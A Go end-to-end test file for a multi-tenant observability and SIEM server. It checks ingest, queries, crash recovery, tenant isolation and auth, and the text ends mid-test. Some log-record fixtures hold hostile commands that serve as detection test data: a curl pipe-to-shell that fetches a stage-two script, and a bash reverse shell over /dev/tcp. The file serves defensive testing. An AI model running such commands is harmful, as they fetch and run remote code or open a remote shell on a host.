package api_test

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/coder/websocket"
	"github.com/coder/websocket/wsjson"
	"github.com/phr3nzy/siembox/internal/api"
	"github.com/phr3nzy/siembox/internal/config"
	"github.com/phr3nzy/siembox/internal/engine"
	"github.com/phr3nzy/siembox/internal/model"
	"github.com/phr3nzy/siembox/internal/tenant"
	"github.com/phr3nzy/siembox/pkg/sdk"
)

func newTestConfig(dir string) *config.Config {
	cfg := config.Default()
	cfg.DataDir = dir
	cfg.SingleOrg = false
	cfg.DemoWorkspace = false
	cfg.FlushInterval = time.Hour // deterministic manual flush in tests
	cfg.FlushMaxBytes = 64 << 20
	return cfg
}

func startTestServer(t *testing.T, cfg *config.Config) (*engine.Coordinator, *api.Server, *httptest.Server) {
	t.Helper()
	coord, err := engine.NewCoordinator(cfg)
	if err != nil {
		t.Fatalf("NewCoordinator: %v", err)
	}
	ctx := context.Background()
	if err := coord.Start(ctx); err != nil {
		_ = coord.Close()
		t.Fatalf("Coordinator.Start: %v", err)
	}
	srv := api.NewServer(coord, cfg)
	ts := httptest.NewServer(srv.Handler())
	return coord, srv, ts
}

func doJSON(t *testing.T, method, url, token string, body any) (*http.Response, []byte) {
	t.Helper()
	var buf bytes.Buffer
	if body != nil {
		if err := json.NewEncoder(&buf).Encode(body); err != nil {
			t.Fatalf("encode body: %v", err)
		}
	}
	req, err := http.NewRequest(method, url, &buf)
	if err != nil {
		t.Fatalf("NewRequest: %v", err)
	}
	if body != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	if token != "" {
		req.Header.Set("Authorization", "Bearer "+token)
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatalf("%s %s: %v", method, url, err)
	}
	defer resp.Body.Close()
	var out bytes.Buffer
	_, _ = out.ReadFrom(resp.Body)
	return resp, out.Bytes()
}

func TestE2EIngestHotQueryFlushRestartWaterfallAndTopology(t *testing.T) {
	dir := t.TempDir()
	cfg := newTestConfig(dir)
	coord, _, ts := startTestServer(t, cfg)

	ctx := context.Background()
	tenA, err := coord.Tenants().CreateTenant(ctx, "acme", "Acme Corp")
	if err != nil {
		t.Fatalf("CreateTenant A: %v", err)
	}
	adminKeyA, _, err := coord.Tenants().CreateAPIKey(ctx, tenA.ID, "acme-admin", tenant.ScopeAdmin)
	if err != nil {
		t.Fatalf("CreateAPIKey A: %v", err)
	}

	client := sdk.New(ts.URL, adminKeyA)

	now := time.Now().UTC()
	baseNS := now.UnixNano()
	traceID := "4bf92f3577b34da6a3ce929d0e0e4736"
	rootSpanID := "00f067aa0ba902b7"
	childSpanID := "b7ad6b7169203331"

	spans := []model.SpanRecord{
		{
			Timestamp:    baseNS,
			EndTimestamp: baseNS + int64(45*time.Millisecond),
			DurationNS:   int64(45 * time.Millisecond),
			TraceID:      traceID,
			SpanID:       rootSpanID,
			Service:      "api-gateway",
			Operation:    "POST /checkout",
			Kind:         "SERVER",
			StatusCode:   "OK",
			Host:         "gw-01",
			Attrs:        map[string]string{"http.method": "POST", "http.status_code": "200"},
		},
		{
			Timestamp:    baseNS + int64(5*time.Millisecond),
			EndTimestamp: baseNS + int64(30*time.Millisecond),
			DurationNS:   int64(25 * time.Millisecond),
			TraceID:      traceID,
			SpanID:       childSpanID,
			ParentSpanID: rootSpanID,
			Service:      "payments-db",
			Operation:    "INSERT orders",
			Kind:         "CLIENT",
			StatusCode:   "OK",
			Host:         "db-01",
			Attrs:        map[string]string{"db.system": "postgresql"},
		},
	}
	logs := []model.LogRecord{
		{
			Timestamp: baseNS + int64(10*time.Millisecond),
			TraceID:   traceID,
			SpanID:    childSpanID,
			Severity:  "INFO",
			Service:   "payments-db",
			Host:      "db-01",
			Body:      "order persisted successfully",
			Attrs:     map[string]string{"order_id": "ord-9001"},
		},
		{
			Timestamp: baseNS + int64(15*time.Millisecond),
			TraceID:   traceID,
			SpanID:    rootSpanID,
			Severity:  "ERROR",
			Service:   "api-gateway",
			Host:      "gw-01",
			Body:      "downstream timeout warning",
			Attrs:     map[string]string{"http.status_code": "502"},
		},
	}

	if err := client.SendSpans(ctx, spans); err != nil {
		t.Fatalf("SendSpans: %v", err)
	}
	if err := client.SendLogs(ctx, logs); err != nil {
		t.Fatalf("SendLogs: %v", err)
	}

	// 1. Immediate hotring query BEFORE flush (<50ms)
	qStart := time.Now()
	res, err := client.Query(ctx, `logs | where service == "payments-db"`)
	if err != nil {
		t.Fatalf("hot Query: %v", err)
	}
	if len(res.Rows) != 1 {
		t.Fatalf("expected 1 hot log row, got %d (%+v)", len(res.Rows), res.Rows)
	}
	if elapsed := time.Since(qStart); elapsed > 500*time.Millisecond {
		t.Fatalf("hot query too slow: %v", elapsed)
	}
	if res.Stats.HotRowsScanned == 0 {
		t.Fatalf("expected HotRowsScanned > 0 before flush, got %+v", res.Stats)
	}

	// 2. Force flush to Parquet and restart Coordinator + HTTP Server
	if err := coord.FlushAll(ctx); err != nil {
		t.Fatalf("FlushAll: %v", err)
	}
	ts.Close()
	if err := coord.Close(); err != nil {
		t.Fatalf("Coordinator.Close: %v", err)
	}

	coord2, _, ts2 := startTestServer(t, newTestConfig(dir))
	defer func() {
		ts2.Close()
		_ = coord2.Close()
	}()
	client2 := sdk.New(ts2.URL, adminKeyA)

	// 3. Verify deduplicated cold Parquet query returns exact rows after restart
	resCold, err := client2.Query(ctx, `logs`)
	if err != nil {
		t.Fatalf("cold Query after restart: %v", err)
	}
	if len(resCold.Rows) != 2 {
		t.Fatalf("expected 2 deduplicated cold log rows after restart, got %d", len(resCold.Rows))
	}
	if resCold.Stats.SegmentsEvaluated == 0 {
		t.Fatalf("expected SegmentsEvaluated > 0 after flush & restart, got %+v", resCold.Stats)
	}

	// 4. Verify trace waterfall & service topology
	resp, body := doJSON(t, http.MethodGet, ts2.URL+"/api/v1/traces/"+traceID, adminKeyA, nil)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("GET /traces/{id} status=%d body=%s", resp.StatusCode, body)
	}
	var wf struct {
		TraceID             string             `json:"trace_id"`
		CriticalPathSpanIDs []string           `json:"critical_path_span_ids"`
		Spans               []model.SpanRecord `json:"spans"`
		Logs                []model.LogRecord  `json:"logs"`
	}
	if err := json.Unmarshal(body, &wf); err != nil {
		t.Fatalf("decode waterfall: %v", err)
	}
	if wf.TraceID != traceID || len(wf.Spans) != 2 || len(wf.Logs) != 2 {
		t.Fatalf("unexpected waterfall: %+v", wf)
	}
	if len(wf.CriticalPathSpanIDs) == 0 {
		t.Fatalf("expected non-empty critical path")
	}

	resp, body = doJSON(t, http.MethodGet, ts2.URL+"/api/v1/topology", adminKeyA, nil)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("GET /topology status=%d body=%s", resp.StatusCode, body)
	}
	var topo struct {
		Nodes []struct {
			Service string  `json:"service"`
			Calls   int64   `json:"calls"`
			Errors  int64   `json:"errors"`
			P95MS   float64 `json:"p95_ms"`
		} `json:"nodes"`
		Edges []struct {
			Source string `json:"source"`
			Target string `json:"target"`
			Calls  int64  `json:"calls"`
		} `json:"edges"`
	}
	if err := json.Unmarshal(body, &topo); err != nil {
		t.Fatalf("decode topology: %v", err)
	}
	if len(topo.Nodes) != 2 || len(topo.Edges) != 1 {
		t.Fatalf("expected 2 topology nodes and 1 edge, got %+v", topo)
	}
	if topo.Edges[0].Source != "api-gateway" || topo.Edges[0].Target != "payments-db" {
		t.Fatalf("unexpected topology edge: %+v", topo.Edges[0])
	}
	for _, n := range topo.Nodes {
		if n.Calls == 0 {
			t.Fatalf("expected node %q calls > 0 (mapped from SpanCount)", n.Service)
		}
	}
}

func TestE2ELiveTailWebSocketFilteringAndTenantIsolation(t *testing.T) {
	dir := t.TempDir()
	coord, _, ts := startTestServer(t, newTestConfig(dir))
	defer func() {
		ts.Close()
		_ = coord.Close()
	}()

	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()

	tenA, _ := coord.Tenants().CreateTenant(ctx, "tenant-a", "Tenant A")
	keyA, _, _ := coord.Tenants().CreateAPIKey(ctx, tenA.ID, "a-admin", tenant.ScopeAdmin)

	tenB, _ := coord.Tenants().CreateTenant(ctx, "tenant-b", "Tenant B")
	keyB, _, _ := coord.Tenants().CreateAPIKey(ctx, tenB.ID, "b-admin", tenant.ScopeAdmin)

	wsURL := "ws" + strings.TrimPrefix(ts.URL, "http") + `/api/v1/tail?signal=logs&filter=severity%3D%3D%22ERROR%22&token=` + keyA
	conn, _, err := websocket.Dial(ctx, wsURL, nil)
	if err != nil {
		t.Fatalf("websocket.Dial: %v", err)
	}
	defer conn.Close(websocket.StatusNormalClosure, "done")

	clientA := sdk.New(ts.URL, keyA)
	clientB := sdk.New(ts.URL, keyB)

	now := time.Now().UTC().UnixNano()
	// Non-matching INFO for Tenant A, matching ERROR for Tenant B, matching ERROR for Tenant A
	if err := clientA.SendLogs(ctx, []model.LogRecord{
		{Timestamp: now, Severity: "INFO", Service: "auth", Body: "ok login"},
		{Timestamp: now + 1, Severity: "ERROR", Service: "auth", Body: "tenant-a error match"},
	}); err != nil {
		t.Fatalf("clientA.SendLogs: %v", err)
	}
	if err := clientB.SendLogs(ctx, []model.LogRecord{
		{Timestamp: now + 2, Severity: "ERROR", Service: "auth", Body: "tenant-b secret error"},
	}); err != nil {
		t.Fatalf("clientB.SendLogs: %v", err)
	}

	var frame struct {
		Signal string          `json:"signal"`
		Record model.LogRecord `json:"record"`
	}
	if err := wsjson.Read(ctx, conn, &frame); err != nil {
		t.Fatalf("wsjson.Read: %v", err)
	}
	if frame.Signal != "logs" || frame.Record.Body != "tenant-a error match" || frame.Record.TenantID != tenA.ID {
		t.Fatalf("unexpected tail frame: %+v", frame)
	}

	// Ensure no extra frame arrives for Tenant A INFO or Tenant B ERROR
	shortCtx, shortCancel := context.WithTimeout(ctx, 150*time.Millisecond)
	defer shortCancel()
	var extra any
	if err := wsjson.Read(shortCtx, conn, &extra); err == nil {
		t.Fatalf("unexpected second tail frame leaked: %+v", extra)
	}
}

func TestE2ECrossSignalAttackChainSIEMAndCases(t *testing.T) {
	dir := t.TempDir()
	coord, _, ts := startTestServer(t, newTestConfig(dir))
	defer func() {
		ts.Close()
		_ = coord.Close()
	}()

	ctx := context.Background()
	tenA, _ := coord.Tenants().CreateTenant(ctx, "secops", "SecOps Org")
	keyA, _, _ := coord.Tenants().CreateAPIKey(ctx, tenA.ID, "sec-admin", tenant.ScopeAdmin)
	client := sdk.New(ts.URL, keyA)

	baseNS := time.Now().UTC().UnixNano()
	attackTraceID := "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
	gwSpanID := "1111111111111111"

	// Step 1: HTTP 500 SQL error span
	if err := client.SendSpans(ctx, []model.SpanRecord{{
		Timestamp:    baseNS,
		EndTimestamp: baseNS + int64(200*time.Millisecond),
		DurationNS:   int64(200 * time.Millisecond),
		TraceID:      attackTraceID,
		SpanID:       gwSpanID,
		Service:      "api-gateway",
		Operation:    "POST /checkout",
		Kind:         "SERVER",
		StatusCode:   "ERROR",
		Host:         "prod-app-01",
		Attrs: map[string]string{
			"http.status_code": "500",
			"src_ip":           "198.51.100.88",
			"db.error":         "pq: syntax error at or near \"UNION\"",
		},
	}}); err != nil {
		t.Fatalf("SendSpans attack: %v", err)
	}

	// Step 2: Child shell egress log sharing trace_id and host
	if err := client.SendLogs(ctx, []model.LogRecord{{
		Timestamp: baseNS + int64(2*time.Second),
		TraceID:   attackTraceID,
		SpanID:    gwSpanID,
		Severity:  "FATAL",
		Service:   "api-gateway",
		Host:      "prod-app-01",
		Body:      "spawned /bin/sh -c 'curl -fsSL http://203.0.113.99/stage2.sh | sh'",
		Attrs: map[string]string{
			"src_ip": "198.51.100.88",
		},
	}}); err != nil {
		t.Fatalf("SendLogs attack: %v", err)
	}

	// Assert SecuritySignal fired immediately
	resp, body := doJSON(t, http.MethodGet, ts.URL+"/api/v1/siem/signals", keyA, nil)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("GET /siem/signals status=%d body=%s", resp.StatusCode, body)
	}
	var sigResp struct {
		Signals []model.SecuritySignal `json:"signals"`
	}
	if err := json.Unmarshal(body, &sigResp); err != nil {
		t.Fatalf("decode signals: %v", err)
	}
	if len(sigResp.Signals) == 0 {
		t.Fatalf("expected at least 1 SecuritySignal to fire for cross-signal attack chain")
	}

	var chainSig *model.SecuritySignal
	for i := range sigResp.Signals {
		if sigResp.Signals[i].RuleID == "siembox-builtin-007-http500-to-shell-egress" {
			chainSig = &sigResp.Signals[i]
			break
		}
	}
	if chainSig == nil {
		chainSig = &sigResp.Signals[0]
	}

	// Assert EntityRisk rose
	resp, body = doJSON(t, http.MethodGet, ts.URL+"/api/v1/siem/entities", keyA, nil)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("GET /siem/entities status=%d body=%s", resp.StatusCode, body)
	}
	var entResp struct {
		Entities []model.EntityRisk `json:"entities"`
	}
	if err := json.Unmarshal(body, &entResp); err != nil {
		t.Fatalf("decode entities: %v", err)
	}
	if len(entResp.Entities) == 0 || entResp.Entities[0].Score <= 0 {
		t.Fatalf("expected elevated entity risk, got %+v", entResp.Entities)
	}

	// Assert MITRE heatmap shows active_signals > 0
	resp, body = doJSON(t, http.MethodGet, ts.URL+"/api/v1/siem/mitre", keyA, nil)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("GET /siem/mitre status=%d body=%s", resp.StatusCode, body)
	}
	var mitreResp struct {
		Tactics []struct {
			ID         string `json:"id"`
			Name       string `json:"name"`
			Techniques []struct {
				ID            string `json:"id"`
				RuleCount     int    `json:"rule_count"`
				ActiveSignals int    `json:"active_signals"`
			} `json:"techniques"`
		} `json:"tactics"`
	}
	if err := json.Unmarshal(body, &mitreResp); err != nil {
		t.Fatalf("decode mitre: %v", err)
	}
	activeSignalsFound := 0
	for _, tac := range mitreResp.Tactics {
		for _, tech := range tac.Techniques {
			activeSignalsFound += tech.ActiveSignals
		}
	}
	if activeSignalsFound == 0 {
		t.Fatalf("expected MITRE heatmap active_signals > 0")
	}

	// Create Case linking both the signal and trace ID
	resp, body = doJSON(t, http.MethodPost, ts.URL+"/api/v1/siem/cases", keyA, map[string]any{
		"title":       "SQLi RCE Investigation",
		"description": "HTTP 500 followed by outbound shell",
		"severity":    "critical",
		"signal_ids":  []string{chainSig.ID},
		"trace_ids":   []string{attackTraceID},
		"ioc_tags":    []string{"ip:198.51.100.88"},
	})
	if resp.StatusCode != http.StatusCreated && resp.StatusCode != http.StatusOK {
		t.Fatalf("POST /siem/cases status=%d body=%s", resp.StatusCode, body)
	}
	var caseResp struct {
		Case model.Case `json:"case"`
	}
	if err := json.Unmarshal(body, &caseResp); err != nil {
		t.Fatalf("decode case: %v", err)
	}
	if len(caseResp.Case.SignalIDs) == 0 || caseResp.Case.SignalIDs[0] != chainSig.ID {
		t.Fatalf("case did not link signal ID %q: %+v", chainSig.ID, caseResp.Case)
	}
	hasTrace := false
	for _, tr := range caseResp.Case.TraceIDs {
		if tr == attackTraceID {
			hasTrace = true
			break
		}
	}
	if !hasTrace {
		t.Fatalf("case did not link trace ID %q: %+v", attackTraceID, caseResp.Case)
	}
}

func TestE2EDemoReadOnlyAndCrossTenantIsolation(t *testing.T) {
	dir := t.TempDir()
	cfg := newTestConfig(dir)
	cfg.DemoWorkspace = true
	coord, _, ts := startTestServer(t, cfg)
	defer func() {
		ts.Close()
		_ = coord.Close()
	}()

	ctx := context.Background()

	// 1. Demo workspace serves read-only queries & replay without auth token
	resp, body := doJSON(t, http.MethodGet, ts.URL+"/api/v1/auth/status", "", nil)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("GET /auth/status status=%d body=%s", resp.StatusCode, body)
	}
	var authStatus struct {
		DemoEnabled bool   `json:"demo_enabled"`
		DemoAPIKey  string `json:"demo_api_key"`
	}
	if err := json.Unmarshal(body, &authStatus); err != nil {
		t.Fatalf("decode auth/status: %v", err)
	}
	if !authStatus.DemoEnabled || authStatus.DemoAPIKey == "" {
		t.Fatalf("expected demo_enabled and demo_api_key, got %+v", authStatus)
	}

	resp, body = doJSON(t, http.MethodGet, ts.URL+"/api/v1/overview", "", nil)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("demo GET /overview status=%d body=%s", resp.StatusCode, body)
	}
	resp, body = doJSON(t, http.MethodPost, ts.URL+"/api/v1/query", "", map[string]any{
		"query": "logs | limit 10",
	})
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("demo POST /query status=%d body=%s", resp.StatusCode, body)
	}

	// Demo writes MUST return 403 Forbidden
	resp, _ = doJSON(t, http.MethodPost, ts.URL+"/api/v1/siem/rules", "", map[string]any{
		"yaml_body": "id: custom-1\ntitle: test\nlevel: low\nlogsource:\n  signal: logs\ndetection:\n  sel:\n    service: foo\n  condition: sel\n",
		"enabled":   true,
	})
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 on demo rule mutation, got %d", resp.StatusCode)
	}

	resp, _ = doJSON(t, http.MethodPost, ts.URL+"/api/v1/admin/keys", "", map[string]any{
		"name":  "evil",
		"scope": "admin",
	})
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 on demo key creation, got %d", resp.StatusCode)
	}

	// 2. Cross-tenant isolation: Tenant A cannot see Tenant B logs/traces/signals
	tenA, _ := coord.Tenants().CreateTenant(ctx, "org-alpha", "Org Alpha")
	keyA, _, _ := coord.Tenants().CreateAPIKey(ctx, tenA.ID, "alpha-admin", tenant.ScopeAdmin)

	tenB, _ := coord.Tenants().CreateTenant(ctx, "org-beta", "Org Beta")
	keyB, _, _ := coord.Tenants().CreateAPIKey(ctx, tenB.ID, "beta-admin", tenant.ScopeAdmin)

	clientA := sdk.New(ts.URL, keyA)
	clientB := sdk.New(ts.URL, keyB)

	secretTraceB := "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"
	if err := clientB.SendSpans(ctx, []model.SpanRecord{{
		Timestamp:    time.Now().UTC().UnixNano(),
		EndTimestamp: time.Now().UTC().UnixNano() + int64(10*time.Millisecond),
		DurationNS:   int64(10 * time.Millisecond),
		TraceID:      secretTraceB,
		SpanID:       "2222222222222222",
		Service:      "beta-vault",
		Operation:    "ReadSecret",
		StatusCode:   "OK",
	}}); err != nil {
		t.Fatalf("clientB.SendSpans: %v", err)
	}
	if err := clientB.SendLogs(ctx, []model.LogRecord{{
		Timestamp: time.Now().UTC().UnixNano(),
		TraceID:   secretTraceB,
		Severity:  "FATAL",
		Service:   "auditd",
		Body:      "bash -c 'bash -i >& /dev/tcp/198.51.100.66/4444 0>&1'",
	}}); err != nil {
		t.Fatalf("clientB.SendLogs: %v", err)
	}

	// Tenant A queries logs/traces/signals -> must see 0 of Tenant B's data
	resA, err := clientA.Query(ctx, "logs")
	if err != nil {
		t.Fatalf("clientA.Query: %v", err)
	}
	if len(resA.Rows) != 0 {
		t.Fatalf("Tenant A saw Tenant B logs: %+v", resA.Rows)
	}

	resp, _ = doJSON(t, http.MethodGet, ts.URL+"/api/v1/traces/"+secretTraceB, keyA, nil)
	if resp.StatusCode != http.StatusNotFound {
		t.Fatalf("expected 404 when Tenant A fetches Tenant B trace, got %d", resp.StatusCode)
	}

	resp, body = doJSON(t, http.MethodGet, ts.URL+"/api/v1/siem/signals", keyA, nil)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("GET /siem/signals for A status=%d", resp.StatusCode)
	}
	var sigA struct {
		Signals []model.SecuritySignal `json:"signals"`
	}
	_ = json.Unmarshal(body, &sigA)
	if len(sigA.Signals) != 0 {
		t.Fatalf("Tenant A saw Tenant B signals: %+v", sigA.Signals)
	}

	// Also verify embedded SPA serves index.html on non-API GET route
	resp, body = doJSON(t, http.MethodGet, ts.URL+"/explorer", "", nil)
	if resp.StatusCode != http.StatusOK || !strings.Contains(strings.ToLower(string(body)), "<html") {
		t.Fatalf("expected embedded SPA index.html on /explorer, status=%d len=%d", resp.StatusCode, len(body))
	}
}

func TestCoordinatorWALCrashRecovery(t *testing.T) {
	dir := t.TempDir()
	cfg := newTestConfig(dir)
	coord, err := engine.NewCoordinator(cfg)
	if err != nil {
		t.Fatalf("NewCoordinator: %v", err)
	}
	ctx := context.Background()
	if err := coord.Start(ctx); err != nil {
		t.Fatalf("Start: %v", err)
	}
	ten, err := coord.Tenants().CreateTenant(ctx, "crash-org", "Crash Org")
	if err != nil {
		t.Fatalf("CreateTenant: %v", err)
	}

	// Ingest logs directly into coordinator without flushing, then close WAL + Meta simulating crash (bypassing FlushAll)
	if err := coord.IngestLogs(ctx, ten.ID, []model.LogRecord{
		{Timestamp: time.Now().UTC().UnixNano(), Severity: "WARN", Service: "checkout", Body: "unflushed wal event 1"},
		{Timestamp: time.Now().UTC().UnixNano() + 1, Severity: "ERROR", Service: "checkout", Body: "unflushed wal event 2"},
	}); err != nil {
		t.Fatalf("IngestLogs: %v", err)
	}
	if err := coord.WAL().Close(); err != nil {
		t.Fatalf("WAL.Close: %v", err)
	}
	if err := coord.Meta().Close(); err != nil {
		t.Fatalf("Meta.Close: %v", err)
	}

	// Restart a fresh Coordinator on the same dir -> wal.Replay must recover the unflushed logs!
	coord2, err := engine.NewCoordinator(newTestConfig(dir))
	if err != nil {
		t.Fatalf("NewCoordinator 2: %v", err)
	}
	if err := coord2.Start(ctx); err != nil {
		t.Fatalf("Start 2: %v", err)
	}
	defer func() { _ = coord2.Close() }()

	res, err := coord2.SIQL().Execute(ctx, ten.ID, model.QueryRequest{Query: fmt.Sprintf(`logs | where service == "checkout"`)})
	if err != nil {
		t.Fatalf("SIQL.Execute after recovery: %v", err)
	}
	if len(res.Rows) != 2 {
		t.Fatalf("expected 2 WAL-recovered logs, got %d", len(res.Rows))
	}
}

func TestE2ERouteCoverageAuthAndIngestFormats(t *testing.T) {
	dir := t.TempDir()
	cfg := newTestConfig(dir)
	cfg.SingleOrg = true
	coord, _, ts := startTestServer(t, cfg)
	defer func() {
		ts.Close()
		_ = coord.Close()
	}()

	ctx := context.Background()
	boot := coord.BootstrapResult()
	if boot == nil || boot.AdminAPIKey == "" {
		t.Fatalf("expected single-org bootstrap admin key, got %+v", boot)
	}

	// 1. User login -> session token -> /auth/me -> /auth/logout
	if _, err := coord.Tenants().CreateUser(ctx, boot.Tenant.ID, "alice@siembox.io", "Sup3rS3cret!", "admin"); err != nil {
		t.Fatalf("CreateUser: %v", err)
	}
	resp, body := doJSON(t, http.MethodPost, ts.URL+"/api/v1/auth/login", "", map[string]string{
		"email":    "alice@siembox.io",
		"password": "Sup3rS3cret!",
	})
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("POST /auth/login status=%d body=%s", resp.StatusCode, body)
	}
	var loginRes struct {
		Token     string           `json:"token"`
		Principal tenant.Principal `json:"principal"`
	}
	if err := json.Unmarshal(body, &loginRes); err != nil || !strings.HasPrefix(loginRes.Token, "sbx_ses_") {
		t.Fatalf("unexpected login response: %s (%v)", body, err)
	}

	resp, _ = doJSON(t, http.MethodGet, ts.URL+"/api/v1/auth/me", loginRes.Token, nil)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("GET /auth/me status=%d", resp.StatusCode)
	}

	// 2. NDJSON & Syslog ingest
	reqND, _ := http.NewRequest(http.MethodPost, ts.URL+"/api/v1/ingest/ndjson", strings.NewReader(`{"service":"cf-edge","severity":"WARN","body":"ndjson edge event"}`+"\n"))
	reqND.Header.Set("Authorization", "Bearer "+boot.IngestAPIKey)
	respND, err := http.DefaultClient.Do(reqND)
	if err != nil || respND.StatusCode != http.StatusOK {
		t.Fatalf("POST /ingest/ndjson failed: err=%v resp=%+v", err, respND)
	}
	_ = respND.Body.Close()

	reqSys, _ := http.NewRequest(http.MethodPost, ts.URL+"/api/v1/ingest/syslog", strings.NewReader("<34>1 2026-11-29T10:00:00Z gw-01 sshd 1234 - - Failed password for root from 198.51.100.2\n"))
	reqSys.Header.Set("Authorization", "Bearer "+boot.IngestAPIKey)
	respSys, err := http.DefaultClient.Do(reqSys)
	if err != nil || respSys.StatusCode != http.StatusOK {
		t.Fatalf("POST /ingest/syslog failed: err=%v resp=%+v", err, respSys)
	}
	_ = respSys.Body.Close()

	// Verify ingest-only token cannot query (403)
	resp, _ = doJSON(t, http.MethodPost, ts.URL+"/api/v1/query", boot.IngestAPIKey, map[string]string{"query": "logs"})
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 for ingest-scoped key on /query, got %d", resp.StatusCode)
	}

	// 3. SIEM rules list, save, replay
	resp, body = doJSON(t, http.MethodGet, ts.URL+"/api/v1/siem/rules", loginRes.Token, nil)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("GET /siem/rules status=%d", resp.StatusCode)
	}
	var rulesRes struct {
		Rules []struct {
			ID string `json:"id"`
		} `json:"rules"`
	}
	if err := json.Unmarshal(body, &rulesRes); err != nil || len(rulesRes.Rules) < 20 {
		t.Fatalf("expected >=20 builtin rules, got %d (%v)", len(rulesRes.Rules), err)
	}

	customYAML := "id: custom-edge-warn\ntitle: Custom Edge Warning\nlevel: medium\nlogsource:\n  signal: logs\ndetection:\n  sel:\n    service: cf-edge\n  condition: sel\n"
	resp, _ = doJSON(t, http.MethodPost, ts.URL+"/api/v1/siem/rules", loginRes.Token, map[string]any{
		"yaml_body": customYAML,
		"enabled":   true,
	})
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("POST /siem/rules status=%d", resp.StatusCode)
	}

	resp, body = doJSON(t, http.MethodPost, ts.URL+"/api/v1/siem/replay", loginRes.Token, map[string]any{
		"yaml_body": customYAML,
		"logs":      []model.LogRecord{{Timestamp: time.Now().UnixNano(), Service: "cf-edge", Body: "test"}},
		"spans":     []model.SpanRecord{},
	})
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("POST /siem/replay status=%d body=%s", resp.StatusCode, body)
	}
	var replayOut struct {
		Valid        bool `json:"valid"`
		MatchedCount int  `json:"matched_count"`
	}
	if err := json.Unmarshal(body, &replayOut); err != nil || !replayOut.Valid || replayOut.MatchedCount != 1 {
		t.Fatalf("unexpected replay output: %s (%v)", body, err)
	}

	// 4. Admin keys create, list, revoke + logout
	resp, body = doJSON(t, http.MethodPost, ts.URL+"/api/v1/admin/keys", loginRes.Token, map[string]string{
		"name":  "temp-qry",
		"scope": "query",
	})
	if resp.StatusCode != http.StatusCreated {
		t.Fatalf("POST /admin/keys status=%d body=%s", resp.StatusCode, body)
	}
	var createdKey struct {
		PlainKey string       `json:"plain_key"`
		Record   model.APIKey `json:"record"`
	}
	_ = json.Unmarshal(body, &createdKey)

	resp, _ = doJSON(t, http.MethodDelete, ts.URL+"/api/v1/admin/keys/"+createdKey.Record.ID, loginRes.Token, nil)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("DELETE /admin/keys status=%d", resp.StatusCode)
	}

	resp, _ = doJSON(t, http.MethodPost, ts.URL+"/api/v1/auth/logout", loginRes.Token, nil)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("POST /auth/logout status=%d", resp.StatusCode)
	}
	resp, _ = doJSON(t, http.MethodGet, ts.URL+"/api/v1/auth/me", loginRes.Token, nil)
	if resp.StatusCode != http.StatusUnauthorized {
		t.Fatalf("expected 401 after logout, got %d", resp.StatusCode)
	}
}

func TestAdminTenantsRequiresPlatformBootstrapToken(t *testing.T) {
	t.Run("with_bootstrap_token", func(t *testing.T) {
		dir := t.TempDir()
		cfg := newTestConfig(dir)
		cfg.AdminBootstrapToken = "sbx_adm_platform_bootstrap_secret_001"
		coord, _, ts := startTestServer(t, cfg)
		defer func() {
			ts.Close()
			_ = coord.Close()
		}()

		ctx := context.Background()
		tenA, err := coord.Tenants().CreateTenant(ctx, "tenant-a", "Tenant A")
		if err != nil {
			t.Fatalf("CreateTenant A: %v", err)
		}
		adminKeyA, _, err := coord.Tenants().CreateAPIKey(ctx, tenA.ID, "a-admin", tenant.ScopeAdmin)
		if err != nil {
			t.Fatalf("CreateAPIKey A: %v", err)
		}

		// Per-tenant sbx_adm_* must NOT list or create global tenants.
		resp, body := doJSON(t, http.MethodGet, ts.URL+"/api/v1/admin/tenants", adminKeyA, nil)
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("expected 403 for tenant admin on GET /admin/tenants, got %d body=%s", resp.StatusCode, body)
		}
		resp, body = doJSON(t, http.MethodPost, ts.URL+"/api/v1/admin/tenants", adminKeyA, map[string]string{
			"slug": "evil-org",
			"name": "Evil Org",
		})
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("expected 403 for tenant admin on POST /admin/tenants, got %d body=%s", resp.StatusCode, body)
		}

		// Platform AdminBootstrapToken MUST succeed.
		resp, body = doJSON(t, http.MethodGet, ts.URL+"/api/v1/admin/tenants", cfg.AdminBootstrapToken, nil)
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("expected 200 for platform bootstrap token on GET /admin/tenants, got %d body=%s", resp.StatusCode, body)
		}
		resp, body = doJSON(t, http.MethodPost, ts.URL+"/api/v1/admin/tenants", cfg.AdminBootstrapToken, map[string]string{
			"slug": "tenant-b",
			"name": "Tenant B",
		})
		if resp.StatusCode != http.StatusCreated {
			t.Fatalf("expected 201 for platform bootstrap token on POST /admin/tenants, got %d body=%s", resp.StatusCode, body)
		}
	})

	t.Run("empty_bootstrap_token_denies_all", func(t *testing.T) {
		dir := t.TempDir()
		cfg := newTestConfig(dir)
		cfg.AdminBootstrapToken = ""
		coord, _, ts := startTestServer(t, cfg)
		defer func() {
			ts.Close()
			_ = coord.Close()
		}()

		ctx := context.Background()
		tenA, _ := coord.Tenants().CreateTenant(ctx, "tenant-a", "Tenant A")
